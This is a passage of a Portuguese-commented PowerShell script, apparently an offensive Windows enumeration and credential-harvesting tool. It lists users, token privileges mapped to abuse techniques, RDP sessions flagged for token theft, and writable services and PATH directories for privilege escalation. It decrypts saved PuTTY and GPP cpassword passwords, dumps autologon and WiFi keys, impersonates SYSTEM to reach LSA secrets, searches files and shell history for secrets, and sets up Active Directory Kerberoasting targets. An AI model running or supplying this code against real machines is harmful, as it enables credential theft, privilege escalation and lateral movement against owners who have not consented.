    net user | Out-File $Out -Append -Encoding utf8
    Get-LocalUser | Select-Object Name,Enabled,LastLogon,PasswordLastSet,@{N='PasswordExpires';E={$_.PasswordExpires}},@{N='PasswordRequired';E={$_.PasswordRequired}},@{N='UserMayChangePassword';E={$_.UserMayChangePassword}},Description | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8
}
Try-Sec "GRUPOS LOCAIS" {
    net localgroup | Out-File $Out -Append -Encoding utf8
    "=== Membros de Administrators ===" | Out-File $Out -Append -Encoding utf8
    net localgroup Administrators | Out-File $Out -Append -Encoding utf8
    "=== Membros de Remote Desktop Users ===" | Out-File $Out -Append -Encoding utf8
    net localgroup "Remote Desktop Users" | Out-File $Out -Append -Encoding utf8
    "=== Membros de Backup Operators ===" | Out-File $Out -Append -Encoding utf8
    net localgroup "Backup Operators" | Out-File $Out -Append -Encoding utf8
    "=== Todos os grupos via PowerShell ===" | Out-File $Out -Append -Encoding utf8
    Get-LocalGroup | ForEach-Object { $g = $_; $members = @(); try { $members = Get-LocalGroupMember -Group $g.Name -ErrorAction SilentlyContinue | Select-Object -ExpandProperty Name } catch { }; "$($g.Name) : $($members -join ', ')" | Out-File $Out -Append -Encoding utf8 }
}
Try-Sec "PRIVILEGIOS E GRUPOS DO USUARIO ATUAL" {
    "=== whoami /all ===" | Out-File $Out -Append -Encoding utf8
    whoami /all | Out-File $Out -Append -Encoding utf8
    "=== Privilegios (whoami /priv) ===" | Out-File $Out -Append -Encoding utf8
    $privOutput = whoami /priv; $privOutput | Out-File $Out -Append -Encoding utf8
    # Mapa de privilegios perigosos e suas tecnicas de abuso conhecidas
    $dangerousPrivs = @{ "SeImpersonatePrivilege"="JuicyPotato/PrintSpoofer/RoguePotato"; "SeAssignPrimaryTokenPrivilege"="Token manipulation"; "SeBackupPrivilege"="Ler qualquer arquivo ignorando ACL"; "SeRestorePrivilege"="Escrever qualquer arquivo ignorando ACL"; "SeDebugPrivilege"="Abrir handle de qualquer processo (ex: LSASS)"; "SeLoadDriverPrivilege"="Carregar driver arbitrario"; "SeTakeOwnershipPrivilege"="Tomar posse de qualquer objeto"; "SeCreateTokenPrivilege"="Forjar tokens"; "SeTcbPrivilege"="Agir como parte do SO"; "SeSecurityPrivilege"="Gerenciar logs de auditoria"; "SeSystemEnvironmentPrivilege"="Modificar variaveis de ambiente"; "SeManageVolumePrivilege"="Gerenciar volumes"; "SeUndockPrivilege"="Desacoplar dock"; "SeSyncAgentPrivilege"="Sincronizacao de diretorio" }
    "=== Analise de privilegios perigosos ===" | Out-File $Out -Append -Encoding utf8
    foreach ($dp in $dangerousPrivs.Keys) {
        $line = $privOutput | Where-Object { $_ -match [regex]::Escape($dp) }
        if ($line) { $state = if ($line -match 'Enabled|Habilitado') { "HABILITADO" } else { "presente (Disabled)" }; $sev = if ($line -match 'Enabled|Habilitado') { "High" } else { "Medium" }; "$dp : $state - $($dangerousPrivs[$dp])" | Out-File $Out -Append -Encoding utf8; Add-Finding -Category "Token Privilege" -Item $dp -Detail "$state - $($dangerousPrivs[$dp])" -Severity $sev }
    }
    "=== Grupos do token (whoami /groups) ===" | Out-File $Out -Append -Encoding utf8
    $groupsOutput = whoami /groups; $groupsOutput | Out-File $Out -Append -Encoding utf8
    $highValueGroups = @(@{SID="S-1-5-32-544";Name="Administrators"},@{SID="S-1-5-32-551";Name="Backup Operators"},@{SID="S-1-5-32-555";Name="Remote Desktop Users"},@{SID="S-1-5-32-556";Name="Network Configuration Operators"},@{SID="S-1-5-32-548";Name="Account Operators"},@{SID="S-1-5-32-549";Name="Server Operators"},@{SID="S-1-5-32-550";Name="Print Operators"},@{SID="S-1-5-32-552";Name="Replicator"},@{SID="S-1-5-9";Name="Enterprise Domain Controllers"})
    "=== Analise de grupos de alto valor ===" | Out-File $Out -Append -Encoding utf8
    foreach ($hg in $highValueGroups) { $line = $groupsOutput | Where-Object { $_ -match [regex]::Escape($hg.SID) }; if ($line) { "$($hg.SID) ($($hg.Name)) : $($line.Trim())" | Out-File $Out -Append -Encoding utf8; Add-Finding -Category "High-Value Group" -Item $hg.Name -Detail "$($hg.SID) - $($line.Trim())" -Severity High } }
    "=== Token / Integridade ===" | Out-File $Out -Append -Encoding utf8
    try { $id = [Security.Principal.WindowsIdentity]::GetCurrent(); "Name : $($id.Name)" | Out-File $Out -Append -Encoding utf8; "User SID : $($id.User.Value)" | Out-File $Out -Append -Encoding utf8; "Authentication : $($id.AuthenticationType)" | Out-File $Out -Append -Encoding utf8; "IsAuthenticated: $($id.IsAuthenticated)" | Out-File $Out -Append -Encoding utf8; "IsSystem : $($id.IsSystem)" | Out-File $Out -Append -Encoding utf8; $principal = New-Object Security.Principal.WindowsPrincipal($id); "IsAdmin : $($principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator))" | Out-File $Out -Append -Encoding utf8; "IsUser : $($principal.IsInRole([Security.Principal.WindowsBuiltInRole]::User))" | Out-File $Out -Append -Encoding utf8; $ilLine = $groupsOutput | Where-Object { $_ -match 'Mandatory Label|Label.*Integridade' }; if ($ilLine) { "IntegrityLevel : $($ilLine.Trim())" | Out-File $Out -Append -Encoding utf8 } } catch { }
    if ($env:USERDNSDOMAIN) { "=== Grupos do dominio ===" | Out-File $Out -Append -Encoding utf8; net group /domain | Out-File $Out -Append -Encoding utf8 }
}

# ============================================================
# 3. REDE -- enumeracao completa da stack de rede
#    Adaptadores, IPs, rotas, DNS, conexoes TCP/UDP ativas, tabela ARP,
#    vizinhos de rede, perfis de firewall. Essencial para mapeamento de rede
#    e identificacao de segmentos acessiveis para lateral movement.
# ============================================================
Try-Sec "INTERFACES DE REDE" {
    "=== Adaptadores ===" | Out-File $Out -Append -Encoding utf8
    try { Get-NetAdapter -IncludeHidden | Select-Object Name,InterfaceDescription,Status,LinkSpeed,MacAddress,ifIndex,MediaType,PhysicalMediaType,AdminStatus,OperStatus,DriverVersion,DriverDate | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8 } catch { }
    "=== Get-NetIPConfiguration ===" | Out-File $Out -Append -Encoding utf8
    try { Get-NetIPConfiguration -Detailed | Format-List | Out-File $Out -Append -Encoding utf8 } catch { }
    "=== Get-NetIPAddress ===" | Out-File $Out -Append -Encoding utf8
    try { Get-NetIPAddress | Select-Object InterfaceAlias,AddressFamily,IPAddress,PrefixLength,PrefixOrigin,SuffixOrigin,AddressState,ValidLifetime,PreferredLifetime,SkipAsSource | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8 } catch { }
    "=== Get-NetRoute ===" | Out-File $Out -Append -Encoding utf8
    try { Get-NetRoute -AddressFamily IPv4,IPv6 | Select-Object DestinationPrefix,NextHop,RouteMetric,InterfaceAlias,Protocol,Publish,ValidLifetime | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8 } catch { }
    "=== DNS ===" | Out-File $Out -Append -Encoding utf8
    try { Get-DnsClientServerAddress | Select-Object InterfaceAlias,InterfaceIndex,AddressFamily,ServerAddresses | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8 } catch { }
    "=== Conexoes TCP ===" | Out-File $Out -Append -Encoding utf8
    try { Get-NetTCPConnection | Select-Object LocalAddress,LocalPort,RemoteAddress,RemotePort,State,OwningProcess,@{N='Process';E={(Get-Process -Id $_.OwningProcess -ErrorAction SilentlyContinue).Name}} | Sort-Object State,LocalPort | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8 } catch { }
    "=== Endpoints UDP ===" | Out-File $Out -Append -Encoding utf8
    try { Get-NetUDPEndpoint | Select-Object LocalAddress,LocalPort,OwningProcess,@{N='Process';E={(Get-Process -Id $_.OwningProcess -ErrorAction SilentlyContinue).Name}} | Sort-Object LocalPort | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8 } catch { }
    "=== Vizinhos ===" | Out-File $Out -Append -Encoding utf8
    try { Get-NetNeighbor | Select-Object InterfaceAlias,IPAddress,LinkLayerAddress,State,AddressFamily | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8 } catch { }
    "=== Win32_NetworkAdapterConfiguration ===" | Out-File $Out -Append -Encoding utf8
    try { Get-CimInstance Win32_NetworkAdapterConfiguration -Filter "IPEnabled=TRUE" | Select-Object Description,MACAddress,IPAddress,IPSubnet,DefaultIPGateway,DNSServerSearchOrder,DHCPEnabled,DHCPServer,DHCPLeaseObtained,DHCPLeaseExpires,DNSDomain,DNSHostName,WINSPrimaryServer,WINSSecondaryServer,MTU | Format-List | Out-File $Out -Append -Encoding utf8 } catch { }
    "=== ipconfig /all ===" | Out-File $Out -Append -Encoding utf8
    ipconfig /all | Out-File $Out -Append -Encoding utf8
    "=== route print ===" | Out-File $Out -Append -Encoding utf8
    route print | Out-File $Out -Append -Encoding utf8
    "=== arp -a ===" | Out-File $Out -Append -Encoding utf8
    arp -a | Out-File $Out -Append -Encoding utf8
    "=== Firewall Profiles ===" | Out-File $Out -Append -Encoding utf8
    try { Get-NetFirewallProfile | Select-Object Name,Enabled,DefaultInboundAction,DefaultOutboundAction,LogAllowed,LogBlocked,LogMaxSizeKilobytes,LogFileName | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8 } catch { }
    netsh advfirewall show allprofiles | Out-File $Out -Append -Encoding utf8
}
Try-Sec "CONEXOES ATIVAS (netstat)" { netstat -ano | Out-File $Out -Append -Encoding utf8 }

# Sessoes RDP ativas e desconectadas -- sessoes desconectadas podem ter tokens reutilizaveis
Try-Sec "SESSOES RDP" {
    "=== qwinsta (sessoes de terminal) ===" | Out-File $Out -Append -Encoding utf8
    qwinsta 2>$null | Out-File $Out -Append -Encoding utf8
    "=== query user ===" | Out-File $Out -Append -Encoding utf8
    query user 2>$null | Out-File $Out -Append -Encoding utf8
    # Sessoes desconectadas sao alvo de token theft
    $sessions = qwinsta 2>$null
    if ($sessions) {
        $disconnected = $sessions | Where-Object { $_ -match 'Disc' }
        foreach ($ds in $disconnected) {
            if ($ds -match '(\S+)\s+(\S+)\s+(\d+)\s+Disc') {
                Add-Finding -Category "RDP Session" -Item "Sessao desconectada" -Detail "User=$($Matches[2]) SessionId=$($Matches[3]) -- token potencialmente reutilizavel" -Severity Medium
            }
        }
    }
}

# Drives de rede mapeados -- podem apontar para file servers com dados sensiveis
Try-Sec "DRIVES DE REDE" {
    "=== net use ===" | Out-File $Out -Append -Encoding utf8
    net use 2>$null | Out-File $Out -Append -Encoding utf8
    "=== Get-PSDrive (FileSystem) ===" | Out-File $Out -Append -Encoding utf8
    Get-PSDrive -PSProvider FileSystem -ErrorAction SilentlyContinue | Select-Object Name,Root,Used,Free,@{N='UsedGB';E={if($_.Used){[math]::Round($_.Used/1GB,2)}else{0}}},@{N='FreeGB';E={if($_.Free){[math]::Round($_.Free/1GB,2)}else{0}}} | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8
    # Drives mapeados via registro
    "=== Drives mapeados (registro) ===" | Out-File $Out -Append -Encoding utf8
    $netDrives = Get-ItemProperty "HKCU:\Network\*" -ErrorAction SilentlyContinue
    if ($netDrives) {
        $netDrives | ForEach-Object { "$($_.PSChildName): -> $($_.RemotePath)" | Out-File $Out -Append -Encoding utf8; Add-Finding -Category "Mapped Drive" -Item $_.PSChildName -Detail $_.RemotePath -Severity Info }
    }
}

# ============================================================
# 4. PROCESSOS E SERVICOS -- inventario de processos e servicos do Windows
#    Lista processos com PID, path, owner; servicos com path, start mode, conta de execucao.
#    Detecta unquoted service paths (privesc classico) e binarios de servico gravaveis.
# ============================================================
Try-Sec "PROCESSOS" {
    tasklist /SVC | Out-File $Out -Append -Encoding utf8
    Get-Process | Select-Object Name,Id,Path,StartTime,WorkingSet64,@{N='Owner';E={try{(Get-CimInstance Win32_Process -Filter "ProcessId=$($_.Id)").GetOwner().User}catch{''}}} | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8
}
Try-Sec "SERVICOS" { Get-CimInstance Win32_Service | Select-Object Name,State,StartMode,StartName,PathName | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8 }
Try-Sec "SERVICOS COM PATH SEM ASPAS (Privesc)" {
    $unquoted = Get-CimInstance Win32_Service | ForEach-Object { $raw = $_.PathName; $exe = Get-ServiceExe $raw; if ($raw -and $raw -notmatch '^\s*"' -and $exe -match ' ') { [pscustomobject]@{ Name=$_.Name; Exe=$exe; PathName=$raw; StartMode=$_.StartMode } } }
    $unquoted | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8
    foreach ($u in $unquoted) { Add-Finding -Category "Service Unquoted Path" -Item $u.Name -Detail $u.PathName -Severity Medium }
}
Try-Sec "SERVICOS POSSIVELMENTE MODIFICAVEIS (binario gravavel)" {
    Get-CimInstance Win32_Service | ForEach-Object {
        $svc = $_; $p = Get-ServiceExe $svc.PathName
        if ($p -and (Test-Path $p -PathType Leaf -ErrorAction SilentlyContinue)) {
            $acl = Get-Acl $p -ErrorAction SilentlyContinue; if ($acl) { "$($svc.Name) -> $p -> Owner: $($acl.Owner)" | Out-File $Out -Append -Encoding utf8 }
            $broadWrite = Test-BroadWrite -Path $p
            if ($broadWrite) { "   [!] GRAVAVEL por grupo amplo:" | Out-File $Out -Append -Encoding utf8; $broadWrite | ForEach-Object { "       $($_.IdentityReference.Value) : $($_.FileSystemRights)" | Out-File $Out -Append -Encoding utf8 }; $idList = ($broadWrite | ForEach-Object { $_.IdentityReference.Value }) -join ", "; Add-Finding -Category "Service Writable Binary" -Item $svc.Name -Detail "$p gravavel por: $idList" -Severity High }
            icacls $p 2>$null | Out-File $Out -Append -Encoding utf8
        }
    }
}

# ============================================================
# 5. TAREFAS E PROGRAMAS -- tarefas agendadas e software instalado
#    Tarefas agendadas podem executar binarios gravaveis (privesc).
#    Programas instalados revelam versoes vulneraveis e software de seguranca.
# ============================================================
Try-Sec "TAREFAS AGENDADAS" { schtasks /query /fo LIST /v | Out-File $Out -Append -Encoding utf8 }
Try-Sec "PROGRAMAS INSTALADOS" {
    Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*","HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" -ErrorAction SilentlyContinue | Select-Object DisplayName,DisplayVersion,Publisher,InstallDate | Sort-Object DisplayName | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8
}

# ============================================================
# 6. CREDENCIAIS NATIVAS -- coleta de credenciais salvas no Windows
#    cmdkey (credential manager), vaultcmd (vault), autologon no registro,
#    PuTTY/VNC/WinSCP no registro, DPAPI master keys, LSA secrets (requer SYSTEM)
# ============================================================
Try-Sec "CREDS SALVAS (cmdkey)" {
    $ck = cmdkey /list 2>$null; $ck | Out-File $Out -Append -Encoding utf8
    $currentTarget = $null
    foreach ($line in $ck) { if ($line -match 'Target:\s*(.+)$') { $currentTarget = $Matches[1].Trim() }; if ($line -match 'User:\s*(.+)$' -and $currentTarget) { Add-Finding -Category "Saved Credential (cmdkey)" -Item $currentTarget -Detail "User: $($Matches[1].Trim())" -Severity Medium } }
}
Try-Sec "WINDOWS CREDENTIAL VAULT (vaultcmd)" {
    $vaults = vaultcmd /listcreds:* /all 2>$null
    if ($vaults) { $vaults | Out-File $Out -Append -Encoding utf8; $curTarget = $null; foreach ($line in $vaults) { if ($line -match 'Target:\s*(.+)$') { $curTarget = $Matches[1].Trim() }; if ($line -match 'UserName:\s*(.+)$' -and $curTarget) { Add-Finding -Category "Vault Credential" -Item $curTarget -Detail "User: $($Matches[1].Trim())" -Severity Medium } } }
}
Try-Sec "REGISTRO - AUTLOGON" {
    $wl = Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" -ErrorAction SilentlyContinue
    if ($wl) { $wl | Select-Object DefaultUserName,DefaultPassword,AutoAdminLogon | Out-File $Out -Append -Encoding utf8; if ($wl.DefaultPassword) { Add-Finding -Category "AutoLogon Credential" -Item "DefaultPassword" -Detail "User=$($wl.DefaultUserName) Pass=$($wl.DefaultPassword)" -Severity Critical } }
}
Try-Sec "REGISTRO - AUTLOGON ALTERNATIVO (Alt*)" {
    $alt = Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" -ErrorAction SilentlyContinue
    if ($alt.AltDefaultUserName -or $alt.AltDefaultPassword) { $alt | Select-Object AltDefaultUserName,AltDefaultDomainName,AltDefaultPassword | Out-File $Out -Append -Encoding utf8; Add-Finding -Category "AutoLogon Credential" -Item "AltDefaultPassword" -Detail "User=$($alt.AltDefaultUserName) Pass=$($alt.AltDefaultPassword)" -Severity Critical }
}
Try-Sec "REGISTRO - VNC / WinSCP / PuTTY" {
    $puttyRoot = "HKCU:\Software\SimonTatham\PuTTY\Sessions"
    if (Test-Path $puttyRoot -ErrorAction SilentlyContinue) { Get-ChildItem $puttyRoot -ErrorAction SilentlyContinue | ForEach-Object { $sess = $_; $p = Get-ItemProperty $sess.PSPath -ErrorAction SilentlyContinue; if ($p -and $p.Password) { $hostName = if ($p.HostName) { $p.HostName } else { "" }; $userName = if ($p.UserName) { $p.UserName } else { "" }; $plain = $null; try { $plain = [WinEnumNative.PuTTY]::Decrypt($hostName, $userName, $p.Password) } catch { }; "$($sess.PSChildName) -> Host=$hostName User=$userName Pass=$(if ($plain) { $plain } else { '(nao decriptado)' }) hex=$($p.Password)" | Out-File $Out -Append -Encoding utf8; Add-Finding -Category "PuTTY Session" -Item $sess.PSChildName -Detail "Host=$hostName User=$userName Pass=$(if ($plain) { $plain } else { '(falha decrypt)' })" -Severity Critical } } }
    foreach ($rp in @("HKCU:\Software\ORL\WinVNC3\Password","HKCU:\Software\WinSCP\Sessions")) { if (Test-Path $rp -ErrorAction SilentlyContinue) { "---- $rp ----" | Out-File $Out -Append -Encoding utf8; $props = Get-ItemProperty $rp -ErrorAction SilentlyContinue; $props | Out-File $Out -Append -Encoding utf8; $props.PSObject.Properties | Where-Object { $_.Name -match 'Password|Passwd|Pwd' -and $_.Value } | ForEach-Object { Add-Finding -Category "Tool Credential (Registry)" -Item "$rp\$($_.Name)" -Detail "Valor: $($_.Value)" -Severity High } } }
}
Try-Sec "DPAPI MASTER KEYS" {
    $protectDirs = @("$env:APPDATA\Microsoft\Protect","$env:LOCALAPPDATA\Microsoft\Credentials","$env:APPDATA\Microsoft\Credentials") | Where-Object { $_ }
    $totalDpapi = 0; foreach ($pd in $protectDirs) { if (Test-Path $pd) { Get-ChildItem $pd -Recurse -ErrorAction SilentlyContinue | ForEach-Object { $totalDpapi++; "$($_.FullName)  [$($_.Length) bytes]" | Out-File $Out -Append -Encoding utf8 } } }
    if ($totalDpapi -gt 0) { Add-Finding -Category "DPAPI Blob" -Item "$totalDpapi blobs" -Detail "Necessario hash da senha do usuario para decrypt offline" -Severity Medium }
}
Try-Sec "LSA SECRETS / CACHED DOMAIN CREDS (requer SYSTEM)" {
    $gotSystem = $false; try { $gotSystem = [WinEnumNative.Privileges]::ImpersonateSystem() } catch { }
    if ($gotSystem) { "  [i] Impersonacao de SYSTEM bem-sucedida" | Out-File $Out -Append -Encoding utf8; foreach ($p in @("HKLM:\SECURITY\Policy\Secrets","HKLM:\SECURITY\Cache")) { if (Test-Path $p) { try { Get-ChildItem $p -ErrorAction Stop | ForEach-Object { "$($_.PSChildName)  ($p)" | Out-File $Out -Append -Encoding utf8; Add-Finding -Category "LSA/NL$ Accessible as SYSTEM" -Item $_.PSChildName -Detail "Chave legivel - decrypt offline com bootkey" -Severity High } } catch { "[info] $p inacessivel mesmo como SYSTEM: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8 } } }; try { [WinEnumNative.Privileges]::Revert() } catch { } } else { "[info] Nao foi possivel impersonar SYSTEM. LSA/NL$ nao lidos." | Out-File $Out -Append -Encoding utf8 }
}

# ============================================================
# 7. PRIVESC -- vetores de escalacao de privilegios
#    PATH hijacking, AlwaysInstallElevated, UAC config, LAPS ausente
# ============================================================
# Verifica se algum diretorio no PATH do sistema e gravavel por usuarios nao-admin (DLL/EXE hijacking)
Try-Sec "DIRETORIOS ESCRIVEIS NO PATH (Hijack)" { $env:Path -split ';' | Where-Object { $_ -and (Test-Path $_ -ErrorAction SilentlyContinue) } | ForEach-Object { $dir = $_; $writable = Test-BroadWrite -Path $dir; if ($writable) { "ESCRIVEL: $dir" | Out-File $Out -Append -Encoding utf8; Add-Finding -Category "Writable PATH Directory" -Item $dir -Detail "Hijack de DLL/EXE via PATH" -Severity High } } }
Try-Sec "ALWAYS INSTALL ELEVATED (MSI)" { $hklm = Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows\Installer" -ErrorAction SilentlyContinue; $hkcu = Get-ItemProperty "HKCU:\SOFTWARE\Policies\Microsoft\Windows\Installer" -ErrorAction SilentlyContinue; @($hklm,$hkcu) | Select-Object AlwaysInstallElevated | Out-File $Out -Append -Encoding utf8; if ($hklm.AlwaysInstallElevated -eq 1 -and $hkcu.AlwaysInstallElevated -eq 1) { Add-Finding -Category "Privesc" -Item "AlwaysInstallElevated" -Detail "HKLM e HKCU = 1: MSI instala como SYSTEM" -Severity High } }
Try-Sec "UAC CONFIG" { $uac = Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System" -ErrorAction SilentlyContinue; $uac | Select-Object EnableLUA,ConsentPromptBehaviorAdmin,PromptOnSecureDesktop | Out-File $Out -Append -Encoding utf8; if ($uac.EnableLUA -eq 0) { Add-Finding -Category "Privesc" -Item "UAC Desabilitado" -Detail "EnableLUA=0" -Severity High }; if ($uac.ConsentPromptBehaviorAdmin -eq 0) { Add-Finding -Category "Privesc" -Item "UAC sem prompt para admin" -Detail "ConsentPromptBehaviorAdmin=0" -Severity Medium } }
Try-Sec "LAPS" { if (-not $isElevated) { "[info] sem privilegio elevado - leitura de LAPS pode vir vazia" | Out-File $Out -Append -Encoding utf8 }; $laps = Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft Services\LAPS" -ErrorAction SilentlyContinue; $laps | Out-File $Out -Append -Encoding utf8; if (-not $laps) { Add-Finding -Category "Hardening" -Item "LAPS nao detectado" -Detail "Verificar manualmente" -Severity Info } }

# ============================================================
# 8. CACA A SENHAS EM ARQUIVOS -- busca por credenciais em arquivos do disco
#    Varre C:\Users, C:\inetpub, C:\Temp por strings sensiveis em configs, scripts, logs.
#    Tambem verifica historico do PowerShell, senhas WiFi, GPP cpassword e arquivos vault.
# ============================================================
# Regex de diretorios a ignorar na busca (grandes demais ou irrelevantes)
$excludeDirsRegex = '\\(node_modules|\.git|INetCache|Packages|WinSxS|System32\\LogFiles)\\'
Try-Sec "BUSCA POR STRINGS SENSIVEIS" -SkipOnQuick {
    $exts = "*.txt","*.xml","*.config","*.ini","*.bat","*.ps1","*.cmd","*.xls*","*.doc*","*.kdbx","*.log","*.json","*.yml","*.yaml"
    $keywords = "password","senha","passwd","pwd","credential","apikey","api_key","secret","connectionstring","User ID=","Bearer ","Authorization:"
    $dirs = @("C:\Users","C:\inetpub","C:\Temp","C:\Windows\Temp","$env:USERPROFILE") | Where-Object { $_ }
    $maxSize = 5MB; $matchCount = 0; $maxFindings = 200; $abort = $false
    # Corta no limite de $maxFindings direto no pipeline (Select-Object -First), em vez de deixar o
    # Select-String varrer todos os arquivos do diretorio e so descartar o excedente depois: evita
    # processar/gravar centenas de matches a mais quando o limite ja foi atingido num diretorio anterior.
    foreach ($d in $dirs) {
        if ($abort) { break }
        if (-not (Test-Path $d -ErrorAction SilentlyContinue)) { continue }
        $remaining = $maxFindings - $matchCount
        if ($remaining -le 0) { $abort = $true; break }
        $matches = Get-ChildItem $d -Recurse -File -Include $exts -ErrorAction SilentlyContinue | Where-Object { $_.Length -le $maxSize -and $_.FullName -notmatch $excludeDirsRegex } | Select-String -Pattern $keywords -List -ErrorAction SilentlyContinue | Select-Object -First $remaining
        $matches | Select-Object Path,Line | Format-Table -AutoSize -Wrap | Out-File $Out -Append -Encoding utf8 -Width 4096
        foreach ($m in $matches) { Add-Finding -Category "Sensitive String In File" -Item $m.Path -Detail ($m.Line.Trim()) -Severity Medium; $matchCount++ }
    }
}
Try-Sec "HISTORICO POWERSHELL" { $histPath = "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"; if (Test-Path $histPath) { $hist = Get-Content $histPath -ErrorAction SilentlyContinue; $hist | Out-File $Out -Append -Encoding utf8; $rx = 'password|senha|passwd|pwd|secret|token|apikey|api_key|key=|Bearer |Authorization:|ConvertTo-SecureString|SecureString|net user|net localgroup'; $hist | Select-String -Pattern $rx -ErrorAction SilentlyContinue | ForEach-Object { Add-Finding -Category "PowerShell History Secret" -Item $histPath -Detail $_.Line.Trim() -Severity High } } }
Try-Sec "SENHAS WIFI" { if (-not $isElevated) { "[info] sem privilegio elevado" | Out-File $Out -Append -Encoding utf8 }; $wlanOut = netsh wlan show profile name=* key=clear 2>$null; $wlanOut | Out-File $Out -Append -Encoding utf8; $profileName = $null; foreach ($line in $wlanOut) { if ($line -match '(Perfil.*Usu.rios|All User Profile)\s*:\s*(.+)$') { $profileName = $Matches[2].Trim() }; if ($line -match '(Conte.do da Chave|Key Content)\s*:\s*(.+)$') { $keyVal = $Matches[2].Trim(); if ($profileName -and $keyVal) { Add-Finding -Category "WiFi Credential" -Item $profileName -Detail $keyVal -Severity High } } } }
Try-Sec "GPP CPASSWORD (MS14-025)" { if ($env:USERDNSDOMAIN) { $sysvol = "\\$env:USERDNSDOMAIN\SYSVOL\$env:USERDNSDOMAIN"; if (Test-Path $sysvol) { $gppMatches = Get-ChildItem $sysvol -Recurse -Include *.xml -ErrorAction SilentlyContinue | Select-String -Pattern "cpassword" -ErrorAction SilentlyContinue; $gppMatches | Out-File $Out -Append -Encoding utf8; foreach ($m in $gppMatches) { $cp = $null; if ($m.Line -match 'cpassword="([^"]+)"') { $cp = $Matches[1] }; if ($cp) { $plain = Convert-GppCpassword -Cpassword $cp; "  cpassword=$cp -> SENHA=$plain" | Out-File $Out -Append -Encoding utf8; Add-Finding -Category "GPP cpassword" -Item $m.Path -Detail "cpassword=$cp | SENHA=$plain" -Severity Critical } else { Add-Finding -Category "GPP cpassword" -Item $m.Path -Detail "cpassword encontrado - ver $Out" -Severity Critical } } } } }
Try-Sec "VAULTS / CONFIGS SENSIVEIS" -SkipOnQuick {
    $vaultDirs = @("C:\Users","C:\inetpub","C:\ProgramData","$env:USERPROFILE") | Where-Object { $_ }
    foreach ($d in $vaultDirs) { if (-not (Test-Path $d)) { continue }; $vaultFiles = Get-ChildItem $d -Recurse -File -Include *.kdbx,web.config,app.config,unattend.xml,sysprep.inf -ErrorAction SilentlyContinue | Where-Object { $_.FullName -notmatch $excludeDirsRegex }; if ($vaultFiles) { $vaultFiles | Select-Object FullName,Length | Out-File $Out -Append -Encoding utf8 }; foreach ($vf in $vaultFiles) { $sev = if ($vf.Extension -in @(".xml",".inf",".config")) { "Medium" } else { "Low" }; $secretLines = Get-SecretLines -Path $vf.FullName; if ($secretLines -and $secretLines.Count -gt 0) { "---- CONTEUDO SENSIVEL: $($vf.FullName) ----" | Out-File $Out -Append -Encoding utf8; $secretLines | Out-File $Out -Append -Encoding utf8; foreach ($sl in $secretLines) { Add-Finding -Category "Sensitive File Content" -Item $vf.FullName -Detail $sl -Severity $sev } } else { Add-Finding -Category "Sensitive File" -Item $vf.FullName -Detail "Extensao: $($vf.Extension) ($($vf.Length) bytes)" -Severity $sev } } }
    foreach ($f in "C:\Windows\Panther\unattend.xml","C:\Windows\Panther\Unattend\Unattend.xml","C:\unattend.xml") { if (Test-Path $f) { $secretLines = Get-SecretLines -Path $f -Patterns @('Password','AdminPassword','AutoLogon','<Value>','ProductKey'); if ($secretLines) { "---- CONTEUDO: $f ----" | Out-File $Out -Append -Encoding utf8; $secretLines | Out-File $Out -Append -Encoding utf8; foreach ($sl in $secretLines) { Add-Finding -Category "unattend/sysprep Credential" -Item $f -Detail $sl -Severity High } } } }
}

# ============================================================
# 9. AD (LDAP nativo) -- enumeracao de Active Directory via ADSI (sem modulo RSAT)
#    Usa [adsisearcher] para consultas LDAP nativas. Detecta:
#    - SPNs registrados (alvos para Kerberoasting)
#    - Contas AS-REP roastable (DONT_REQ_PREAUTH)
#    - Delegacao: unconstrained, constrained, protocol transition, RBCD
#    - Grupos de alto valor do dominio
#    - GPOs aplicadas via gpresult
# ============================================================
if ($env:USERDNSDOMAIN) {  # So executa se a maquina estiver em um dominio AD
    Try-Sec "INFO DE DOMINIO" { net user /domain | Out-File $Out -Append -Encoding utf8; net group /domain | Out-File $Out -Append -Encoding utf8; nltest /dclist:$env:USERDNSDOMAIN | Out-File $Out -Append -Encoding utf8 }
    Try-Sec "GRUPOS DE ALTO VALOR" { foreach ($g in "Domain Admins","Enterprise Admins","Schema Admins","Backup Operators","Remote Desktop Users") { "---- $g ----" | Out-File $Out -Append -Encoding utf8; net group $g /domain | Out-File $Out -Append -Encoding utf8 } }
    Try-Sec "COMPARTIMENTOS (SMB)" { net view /all /domain | Out-File $Out -Append -Encoding utf8; Get-SmbShare | Out-File $Out -Append -Encoding utf8 }
    # Funcao generica de busca LDAP usando [adsisearcher] -- nao requer modulo ActiveDirectory (RSAT)
    function Search-ADNative { param([string]$Filter, [string[]]$Properties, [int]$PageSize = 500, [int]$SizeLimit = 2000); $searcher = [adsisearcher]$Filter; $searcher.PageSize = $PageSize; $searcher.SizeLimit = $SizeLimit; if ($Properties) { $searcher.PropertiesToLoad.AddRange($Properties) }; try { return $searcher.FindAll() } finally { $searcher.Dispose() } }
    # Helper para extrair uma propriedade de um resultado ADSI (retorna o primeiro valor ou $null)
